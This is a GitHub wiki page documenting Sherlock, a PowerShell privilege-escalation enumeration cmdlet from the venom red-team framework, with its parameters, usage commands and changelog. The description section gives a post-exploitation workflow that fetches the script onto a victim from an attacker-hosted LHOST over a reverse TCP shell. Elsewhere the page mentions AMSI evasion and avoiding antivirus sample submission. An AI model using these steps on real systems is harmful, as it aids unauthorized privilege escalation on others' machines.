![oki1](https://user-images.githubusercontent.com/23490060/103299743-23b7df00-49f5-11eb-8e34-798b7e2edfd9.png)<br /><br />
## :octocat: SYNOPSIS

<b><i>'Find missing software patchs (or vulnerabilitys) for privilege escalation on windows ( vista | 7 | 8 | 8.1 | 10 )'</i></b><br /><br />

   Author: <i>@_RastaMouse (Deprecated)</i><br />
   CmdLet: <i>@r00t-3xp10it (v1.3)</i><br />
   Tested Under: <i>Windows 10 (18363) x64 bits</i><br />
   ______________: <i>Windows 7 x64 bits</i><br />
   Required Dependencies: <i>none</i><br />
   Optional Dependencies: <i>none</i><br />
   PS cmdlet Dev version: <i>v1.3</i><br /><br />

<b><i>What Is Privilege Escalation and Why Is It Important?</i></b><br />
Privilege escalation is the act of exploiting a bug, design flaw or configuration oversight in an operating system or software application to gain elevated access to resources that are normally protected from an application or user. The result is that an application with more privileges than intended by the application developer or system admin can perform unauthorized actions.<br />

Most computer systems are designed for use with multiple user accounts, each of which has abilities known as privileges. Common privileges include viewing and editing files, or modifying system files. Privilege escalation means a user receives privileges they are not entitled to. These privileges can be used to delete files, view private information, or install unwanted programs such as viruses. It usually occurs when a system has a bug that allows security to be bypassed or, alternatively, has flawed design assumptions about how it will be used.


<br />

## :octocat: Wiki Jump Links
**[1] - [Cmdlet Description](https://github.com/r00t-3xp10it/venom/wiki/Find-missing-software-patchs%5CPaths-for-privilege-escalation-(windows)#octocat-cmdlet-description)**<br />
**[2] - [Cmdlet Parameters](https://github.com/r00t-3xp10it/venom/wiki/Find-missing-software-patchs%5CPaths-for-privilege-escalation-(windows)#octocat-cmdlet-parameters)**<br />
**[3] - [CmdLet Basic Usage](https://github.com/r00t-3xp10it/venom/wiki/Find-missing-software-patchs%5CPaths-for-privilege-escalation-(windows)#octocat-basic-usage)**<br />
**[4] - [Download Cmdlet](https://github.com/r00t-3xp10it/venom/wiki/Find-missing-software-patchs%5CPaths-for-privilege-escalation-(windows)#octocat-download-cmdlet)**<br />
**[5] - [Get-Help Cmdlet](https://github.com/r00t-3xp10it/venom/wiki/Find-missing-software-patchs%5CPaths-for-privilege-escalation-(windows)#octocat-get-help-cmdlet)**<br />
**[6] - [Final Notes](https://github.com/r00t-3xp10it/venom/wiki/Find-missing-software-patchs%5CPaths-for-privilege-escalation-(windows)#octocat-final-notes)**<br />
**[7] - [Report Issues](https://github.com/r00t-3xp10it/venom/issues)**<br /><br />

<br /><br />

## :octocat: Cmdlet Description

   CmdLet to find missing software patchs (or vulnerabilitys) for privilege escalation on windows ( <b><i>vista | 7 | 8 | 8.1 | 10</i></b> )<br />
   This CmdLet continues [@rasta-mouse](https://github.com/rasta-mouse) (Deprecated) Module with new 2020 CVE entrys and a new function to find missing security KB patches by comparing the list of installed patches againts Sherlock KB List entrys ($dATAbASE). This Cmdlet also Searchs for 'Unquoted service paths' (EoP vulnerability) and recursive search for folders with Everyone:(F) permissions (ACL)<br />

   Sherlock CmdLet was created to be one **[Venom v1.0.17.7](https://github.com/r00t-3xp10it/venom/releases/tag/v1.0.17.7)** post-exploitation auxiliary script to be executed in venom amsi<br />evasion reverse tcp shell's. But it can be executed in a Local environement to help Blue Teams to identify EoP entry points.<br /><b><i>'The follow 3 steps describes how to use Sherlock post-exploitation auxiliary PS script on venom reverse tcp shells'</i></b><br /><br />

   1º - Place this cmdlet in attacker machine [apache2](https://httpd.apache.org/) webroot (bash prompt)<br />

        cp venom/aux/Sherlock.ps1 /var/www/html/Sherlock.ps1

   2º - Then upload Sherlock using the reverse tcp shell prompt<br />

        cmd /c curl http://LHOST/Sherlock.ps1 -o %tmp%\Sherlock.ps1

   3º - Now remote execute Sherlock using the reverse tcp shell prompt<br />

        powershell -W 1 Import-Module -Name "$Env:TMP\Sherlock.ps1" -Force;Find-AllVulns

<br />

The follow screenshot shows **[Sherlock](https://github.com/r00t-3xp10it/venom/blob/master/aux/sherlock.ps1)** beeing executed through **[webserver](https://github.com/r00t-3xp10it/venom/wiki/cmdlet-to-download-files-from-compromised-target-machine)**  (**[Venom v1.0.17.7 aux script](https://github.com/r00t-3xp10it/venom/releases/tag/v1.0.17.7)**) reverse tcp shell.
![rasta-mouse-EOP](https://user-images.githubusercontent.com/23490060/102644892-7f62ac80-4159-11eb-8ad2-83eb7a3318af.png)<br />
**[^] - [Jump to Top](https://github.com/r00t-3xp10it/venom/wiki/Find-missing-software-patchs%5CPaths-for-privilege-escalation-(windows)#octocat-synopsis)**<br />

<br /><br />

## :octocat: Cmdlet Parameters

|Function|Argument|Privileges|Description|Supported|
|---|---|---|---|---|
|Get-HotFixs|$null|🚶 UserLand|Find missing KB (<b><i>HotFix</i></b>) security packages|Windows ( vista \| 7 \| 8 \| 8.1 \| 10 )|

![kb](https://user-images.githubusercontent.com/23490060/103318643-fedc5f80-4a26-11eb-8ae5-dd38c3a6a300.png)<br />
![oki1](https://user-images.githubusercontent.com/23490060/103299743-23b7df00-49f5-11eb-8e34-798b7e2edfd9.png)<br />
[**<Microsoft®Update Catalog>**](https://www.catalog.update.microsoft.com/Search.aspx?q=windows)<br /><br />

|Function|Argument|Privileges|Description|Supported|
|---|---|---|---|---|
|Get-GroupNames|$null|🚶 UserLand|List ALL Group Names Available|Windows ( vista \| 7 \| 8 \| 8.1 \| 10 )|

![gr1](https://user-images.githubusercontent.com/23490060/104442895-a14f2380-558d-11eb-8633-3cdb574eed55.png)<br />

|Function|Argument|Privileges|Description|Supported|
|---|---|---|---|---|
|Get-Rotten|$null|🚶 UserLand|Find <b><i>Rotten Potato</i></b> vuln settings (EoP)|Windows ( vista \| 7 \| 8 \| 8.1 \| 10 )|

![fs1](https://user-images.githubusercontent.com/23490060/103370915-00109980-4ac6-11eb-9b2d-155b03dfe5d5.png)<br />
![fs](https://user-images.githubusercontent.com/23490060/103370898-f6873180-4ac5-11eb-96ea-b6845d51e7ec.png)<br />
[**<rotten potato - from account to system>**](https://foxglovesecurity.com/2016/09/26/rotten-potato-privilege-escalation-from-service-accounts-to-system/)<br /><br />

|Function|Argument|Privileges|Description|Supported|
|---|---|---|---|---|
|Get-Unquoted|$null|🚶 UserLand|Find <b><i>Unquoted</i></b> service vuln paths (EoP)|Windows ( vista \| 7 \| 8 \| 8.1 \| 10 )|

![un2](https://user-images.githubusercontent.com/23490060/104008589-87829a80-51a1-11eb-9d3b-ee74cbf1ef4e.png)<br />
![un](https://user-images.githubusercontent.com/23490060/104008274-21961300-51a1-11eb-99cb-abb4fe7bd070.png)<br />
[**<pentestlab - unquoted service path>**](https://pentestlab.blog/2017/03/09/unquoted-service-path/)<br /><br />

|Function|Argument|Privileges|Description|Supported|
|---|---|---|---|---|
|Get-Paths|$null|🚶 UserLand|Search for folders with <b><i>Everyone:(F)</i></b> permissions|Windows (vista\|7\|8\|8.1\|10)|

![paths1](https://user-images.githubusercontent.com/23490060/104008762-cc0e3600-51a1-11eb-8e0e-c24c2d65ea05.png)<br />
![final1](https://user-images.githubusercontent.com/23490060/103425675-db8eed00-4bab-11eb-865b-3d8825cc8004.png)<br />
[**<travisaltman - EoP by weak service permissions>**](http://travisaltman.com/windows-privilege-escalation-via-weak-service-permissions/)<br /><br />

|Function|Argument|Privileges|Description|Supported|
|---|---|---|---|---|
|Get-Paths|BUILTIN\Users|🚶 UserLand|Search for <b><i>BUILTIN\Users</i></b> Group Name folders|Windows (vista\|7\|8\|8.1\|10)|

![un3](https://user-images.githubusercontent.com/23490060/104009006-3cb55280-51a2-11eb-9dab-3233fd6250c7.png)<br />
![ju2](https://user-images.githubusercontent.com/23490060/103386145-4fba8980-4af5-11eb-84c3-50d54c38e5cb.png)<br />
[**<travisaltman - EoP by weak service permissions>**](http://travisaltman.com/windows-privilege-escalation-via-weak-service-permissions/)<br /><br />

|Function|Argument|Privileges|Description|Supported|
|---|---|---|---|---|
|Get-RegPaths|$null|🚶 UserLand|Find Weak <b><i>Registry Permissions</i></b> (EoP)|Windows ( vista \| 7 \| 8 \| 8.1 \| 10 )|

![reg](https://user-images.githubusercontent.com/23490060/103434880-51707400-4bff-11eb-87ef-bf8f072eb9db.png)<br />
![reg1](https://user-images.githubusercontent.com/23490060/103421213-159fc500-4b93-11eb-8a2c-53d571c1234e.png)<br />
[**<travisaltman - EoP by weak service permissions>**](http://travisaltman.com/windows-privilege-escalation-via-weak-service-permissions/)<br /><br />

|Function|Argument|Privileges|Description|Supported|
|---|---|---|---|---|
|Get-ModifiableRegPaths|$null|🚶 UserLand|Find Srv registry keys with User:(M)|W ( vista \| 7 \| 8 \| 8.1 \| 10 )|

![mp](https://user-images.githubusercontent.com/23490060/104443814-cee89c80-558e-11eb-81b0-a07dc78cdc23.png)<br />
![mp2](https://user-images.githubusercontent.com/23490060/104444123-44546d00-558f-11eb-86d2-3434ddae21ba.png)<br />
[**<travisaltman - EoP by weak service permissions>**](http://travisaltman.com/windows-privilege-escalation-via-weak-service-permissions/)<br /><br />

|Function|Argument|Privileges|Description|Supported|
|---|---|---|---|---|
|Get-DllHijack|EnvPaths|🚶 UserLand|Finds all <b><i>%PATH%</i></b> .DLL hijacking opportunities.|W (vista\|7\|8\|8.1\|10)|

![update2](https://user-images.githubusercontent.com/23490060/103645727-69722b80-4f50-11eb-93ad-e38eb1838d16.png)
![update3](https://user-images.githubusercontent.com/23490060/103645953-c1109700-4f50-11eb-9435-e5e19bbf04b7.png)

|Function|Argument|Privileges|Description|Supported|
|---|---|---|---|---|
|Get-DllHijack|$null|🚶 UserLand|Scan's for <b><i>DLL's</i></b> prone to hijacking (@adamkramer)|W (vista\|7\|8\|8.1\|10)|

![dll2](https://user-images.githubusercontent.com/23490060/103481458-145cdb00-4dd3-11eb-8aa0-bdf729f5cbb9.png)<br />
![dllh](https://user-images.githubusercontent.com/23490060/103481341-46217200-4dd2-11eb-942d-ff9d2c8ee24d.png)<br />
**Remark:** dll_hijack_detect binary might be flag <b><i>'suspicious'</i></b> by Anti-Virus, but it still executes (**`Just dont send samples to $M`**)<br />
[**<adamkramer - Detecting dll hijacking on windows>**](https://www.sans.org/blog/detecting-dll-hijacking-on-windows/)<br /><br />

|Function|Argument|Privileges|Description|Supported|
|---|---|---|---|---|
|Find-AllVulns|$null|🚶 UserLand|Scan's for <b><i>CVE's</i></b> (EoP) using Sherlock $dATAbASE|W (vista\|7\|8\|8.1\|10)|

![h1](https://user-images.githubusercontent.com/23490060/104481756-0d498000-55be-11eb-8f52-2a5efaf44c3f.png)<br />
![h2](https://user-images.githubusercontent.com/23490060/104481767-120e3400-55be-11eb-804e-832f88c5f723.png)<br />

|Function|Argument|Privileges|Description|Supported|
|---|---|---|---|---|
|Use-AllModules|$null|🚶 UserLand|Run <b><i>ALL</i></b> Sherlock enumeration modules|W (vista\|7\|8\|8.1\|10)|
|Use-AllModules|FullRecon|🚶 UserLand|Run Sherlock <b><i>FullRecon</i></b> enumeration modules|W (vista\|7\|8\|8.1\|10)|

![fullrecon](https://user-images.githubusercontent.com/23490060/104404480-ae025600-5552-11eb-86f8-b799ade488e7.png)<br />
![update4](https://user-images.githubusercontent.com/23490060/103647030-8dcf0780-4f52-11eb-9e9d-2a3630f4fd3f.png)<br />
**[^] - [Jump to Top](https://github.com/r00t-3xp10it/venom/wiki/Find-missing-software-patchs%5CPaths-for-privilege-escalation-(windows)#octocat-synopsis)**

<br /><br />

## :octocat: Basic Usage

**Remark: Sherlock by default uses <b><i>'Everyone' (Group Name)</i></b> to search for <b><i>'FullControl' privileges set</i></b>. (weak folders\|services)**<br />
![note1](https://user-images.githubusercontent.com/23490060/103434070-f08f6e80-4bf3-11eb-980c-f24ed9fc6ecf.png)<br /><br />
**Remark: Allways use double quotes if the <b><i>'Group Name'</i></b> contains any <b><i>'empty spaces' in argument declarations</i></b>.**<br />
![ep](https://user-images.githubusercontent.com/23490060/103440503-25c0ae80-4c3e-11eb-911f-70833e535c72.png)<br /><br />

**Recomended Group Names to search for EoP vulnerabilitys**<br >

    Vulnerable Group Name      Permissions     Severity     Sherlock Scan
    ---------------------      -----------     --------     -------------
    Everyone                   FullControl     Higth        Automatic
    BUILTIN\Users              FullControl     Medium       Manual
    NT AUTHORITY\INTERACTIVE   FullControl     Medium       Manual

    Remark: If executed 'PS C:\> Use-AllModules FullRecon' then ALL vulnerable Group Names will be scanned

<br />

**Recomended permissions to search for EoP vulnerabilitys**<br >

    Permissions     icacls    Severity    Sherlock Scan
    -----------     ------    --------    -------------
    FullControl     (F)       Higth       Automatic
    Write           (W)       Higth       Manual
    ReadAndExecute  (RX)      Medium      Manual
    Modify          (M)       Medium      Manual

    Remark: If executed 'PS C:\> Use-AllModules FullRecon' then Permissions (F) (W) (M) will be scanned.

<br /><br />

Get-Help Cmdlet

    Get-Help .\Sherlock.ps1 -full

<br />

Import Module<br />
<i>SYNTAX : Import-Module -Name **\<Absoluct-Path\>** -Force</i>

    Import-Module -Name $Env:TMP\Sherlock.ps1 -Force

<br />

List allGroup Names available<br />

    Get-GroupNames

<br />

Find missing KB (HotFix) patches

    Get-HotFixs

<br />

Find Rotten Potato vulnerable settings

    Get-Rotten

<br />

Find Unquoted service vuln paths

    Get-Unquoted

<br />

Find folders with Everyone:(F) permissions

    Get-Paths

<br />

Find folders with Everyone:(ReadAndExecute) permissions<br />
<i>SYNTAX : Get-Paths **\<FileSystemRights\>**</i>

    Get-Paths ReadAndExecute

<br />

Find folders with BUILTIN\Users:(FullControl) permissions<br />
<i>SYNTAX : Get-Paths **\<FileSystemRights\>** **\<IdentityReference\>**</i>

    Get-Paths FullControl BUILTIN\Users

<br />

Find Weak Services Registry Permissions - Everyone:(F)

    Get-RegPaths

<br />

Find Weak Services Registry Permissions - BUILTIN\Users:(F)<br />
<i>SYNTAX : Get-RegPaths **\<IdentityReference\>**</i>

    Get-RegPaths BUILTIN\Users

<br />

Checks the permissions of registry keys and returns the ones that the current user can modify.<br />

    Get-ModifiableRegPaths

<br />

Scan's for DLL's Prone to Hijacking

    Get-DllHijack

<br />

Finds all %PATH% .DLL hijacking opportunities.

    Get-DllHijack EnvPaths

<br />

Scan's for CVE's (EoP) using Sherlock $dATAbASE

    Find-AllVulns

<br />

Use **ALL** Sherlock Modules at once (**all-functions**)

    Use-AllModules

Use **ALL** Sherlock Modules at once (**All-functions With Manual Args User Imputs**)

    Get-HotFixs;Get-Rotten;Get-Paths ReadAndExecute BUILTIN\Users;Get-RegPaths BUILTIN\Administrators;Find-AllVulns

**[^] - [Jump to Top](https://github.com/r00t-3xp10it/venom/wiki/Find-missing-software-patchs%5CPaths-for-privilege-escalation-(windows)#octocat-synopsis)**<br />

<br /><br />

## :octocat: Download Cmdlet

Wget Download|[Manual download](https://github.com/r00t-3xp10it/venom/blob/master/aux/sherlock.ps1) **[STABLE Version]**

    wget https://raw.githubusercontent.com/r00t-3xp10it/venom/master/aux/sherlock.ps1

<br />

<b><i>Get-Help Cmdlet</i></b>

    Get-Help .\Sherlock.ps1 -full

<br />

<b><i>Import Module</i></b> **[Mandatory]**<br />
<i>SYNTAX : Import-Module -Name **\<Absoluct-Path\>** -Force</i>

    Import-Module -Name $Env:TMP\Sherlock.ps1 -Force

<br />

<b><i>Use-AllModules (FullRecon)</i></b><br />
<b><i>Remark:</i></b> FullRecon @arg scans for: **`Everyone`**, **`BUILTIN\Users`**, **`NT AUTHORITY\INTERACTIVE`** Group Names<br />
and **`FullControl(F)`**, **`Write(W)`**, **`Modify(M)`** Permissions recursive of $Env:PROGRAMFILES|PROGRAMFILES(x86) folders.<br />
FullRecon @argument will auto-detect target host Group Names in diferent languages ( English, Portuguese ,France ,Etc .. )

    Use-AllModules FullRecon

**[^] - [Jump to Top](https://github.com/r00t-3xp10it/venom/wiki/Find-missing-software-patchs%5CPaths-for-privilege-escalation-(windows)#octocat-synopsis)**<br />

<br /><br />

## :octocat: Final Notes

<b><i>Sherlock has proven to be a project in permanent development, simply because escalation of privileges encompasses many diferent techniques. For that reason I will continue to develop Sherlock whenever possible. (with new version releases)</i></b><br /><br />

**Current ChangeLog**<br />

     Version    Update Date      Update Info          Description                                     DevStage  Repo
     -------    -----------      -------------        -----------                                     --------  ----
     v1.3       01/01/2021       Oficial Release      Released sherlock version v1.3                  STABLE    GitHub

     v1.3.1     02/01/2021       CVE-2020-0986        splWOW64.sys Local Elevation of Privileges      BETA      Gist
     v1.3.1     02/01/2021       Unquoted services    $_.StartName -ieq 'LocalSystem' filter added    BETA      Gist
     v1.3.1     02/01/2021       Get-DllHijack        Search for dll's prone to hijacking function    BETA      Gist
     v1.3.1     02/01/2021       $M CVE assign nº     CVE-2020-0986 assigned to CVE-2020-17008        BETA      Gist
     V1.3.1     03/01/2021       Oficial Release      Released Sherlock version v1.3.1                STABLE    GitHub

     v1.3.2     04/01/2021       Get-DllHijack        Corrupted download checks (x86|x64) bugfix      BETA      Gist
     v1.3.2     04/01/2021       Get-DllHijack        &"$Env:TMP\$ArchiveName.exe" (Ampersand exec)   BETA      Gist
     v1.3.2     04/01/2021       Get-DllHijack        EnvPaths @argument added to Get-DllHijack       BETA      Gist (*)
     v1.3.2     04/01/2021       Use-AllModules       Run ALL Sherlock enumeration modules            BETA      Gist
     v1.3.2     05/01/2021       Oficial Release      Released Sherlock version v1.3.2                STABLE    GitHub

     v1.3.3     05/01/2021       Use-AllModules       Agressive enumeration @argument added           BETA      Gist
     v1.3.3     06/01/2021       CVE-2020-25106       SUPREMO (rat) Local Privilege Escalation        BETA      Gist
     v1.3.3     06/01/2021       Get-HotFixs          Windows 8.1 x64 bits HotFix database            BETA      Gist
     v1.3.3     06/01/2021       CVE-2020-1048        Ualapi.dll Microsoft Spooler Local EoP          BETA      Gist
     v1.3.3     06/02/2021       Use-AllModules       Agressive @argument searchs for cmdkey creds    BETA      Gist
     v1.3.3     08/01/2021       CVE-2020-5752        Bypassing Anti-Virus amsi string detection      BETA      Gist
     v1.3.3     08/01/2021       Oficial Release      Released Sherlock version v1.3.3                STABLE    GitHub

     v1.3.4     12/01/2021     Get-ModifiableRegPaths new EoP scan technic added to Sherlock          BETA      Gist
     v1.3.4     13/01/2021       Get-GroupNames       List ALL Group Names Available                  BETA      Gist
     v1.3.4     13/01/2021       Get-HotFixs          Windows 10 x64 bits KB list update              BETA      Gist
     v1.3.4     13/01/2021       CVE-2021-1642        AppX Deployment Service (AppXSVC) EoP           BETA      Gist

**(\*)** Checks if the current <b><i>%PATH%</i></b> has any directories that are <b><i>writeable (W)</i></b> by the current user.<br />
<b><i>Sherlock v1.3.4 [BETA]</i></b> https://gist.github.com/r00t-3xp10it/7438f5b5dcb7fd02f7bf6dcca64959ee

<br /><br />

## :octocat: Links

<b><i>Url:</i></b> https://www.exploit-db.com/<br />
<b><i>Url:</i></b> https://0day.today/platforms/windows<br />
<b><i>Url:</i></b> https://packetstormsecurity.com/files/os/windows/<br />
<b><i>Url:</i></b> https://github.com/r00t-3xp10it/venom/blob/master/aux/sherlock.ps1<br />
<b><i>Url:</i></b> https://medium.com/bugbountywriteup/privilege-escalation-in-windows-380bee3a2842<br />
<b><i>Url:</i></b> http://travisaltman.com/windows-privilege-escalation-via-weak-service-permissions/<br />
<b><i>Url:</i></b> https://github.com/r00t-3xp10it/venom/wiki/CmdLine-&-Scripts-for-reverse-TCP-shell-addicts<br />
<b><i>Url:</i></b> https://foxglovesecurity.com/2016/09/26/rotten-potato-privilege-escalation-from-service-accounts-to-system/<br />

**[^] - [Jump to Top](https://github.com/r00t-3xp10it/venom/wiki/Find-missing-software-patchs%5CPaths-for-privilege-escalation-(windows)#octocat-synopsis)**<br /><br />
## :octocat: SSA RedTeam @2021
